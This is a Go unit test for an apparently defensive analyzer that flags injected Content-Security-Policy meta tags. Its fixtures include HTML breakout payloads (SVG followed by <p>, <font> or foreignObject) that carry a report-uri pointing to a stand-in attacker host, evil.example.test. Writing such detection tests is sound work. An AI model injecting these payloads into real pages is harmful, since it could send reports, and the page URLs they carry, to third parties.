package cspreportguard

import (
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

// 2026-12-29: breakout/integration-point meta policies
// are real HTML metas a browser honours.
func TestReview20261229BreakoutMetaJudged(t *testing.T) {
	const home = "https://app.example.test/home"
	meta := `<meta http-equiv="Content-Security-Policy" content="report-uri http://evil.example.test/r">`
	for _, body := range []string{
		`<svg><p>` + meta,
		`<svg><font color="red">` + meta,
		`<svg><foreignObject>` + meta + `</foreignObject></svg>`,
	} {
		entries := Analyze([]models.Exchange{page(home, body)})
		if e, ok := verdicts(entries)[VerdictHTTPEndpoint]; !ok || !e.Loud {
			t.Errorf("breakout meta %q not judged http endpoint: %+v", body, entries)
		}
	}
	// Controls: foreign meta inert, relative report-uri
	// stays same-origin quiet, ordinary http loud.
	if entries := Analyze([]models.Exchange{page(home, `<svg>`+meta+`</svg>`)}); len(entries) != 0 {
		t.Errorf("foreign meta judged: %+v", entries)
	}
	rel := `<meta http-equiv="Content-Security-Policy" content="report-uri /r">`
	for _, body := range []string{rel} {
		entries := Analyze([]models.Exchange{page(home, body)})
		if e, ok := verdicts(entries)[VerdictSameOriginEndpoint]; !ok || e.Loud {
			t.Errorf("same-origin report-uri %q: %+v", body, entries)
		}
	}
	entries := Analyze([]models.Exchange{page(home, meta)})
	if e, ok := verdicts(entries)[VerdictHTTPEndpoint]; !ok || !e.Loud {
		t.Errorf("ordinary http report-uri: %+v", entries)
	}
}
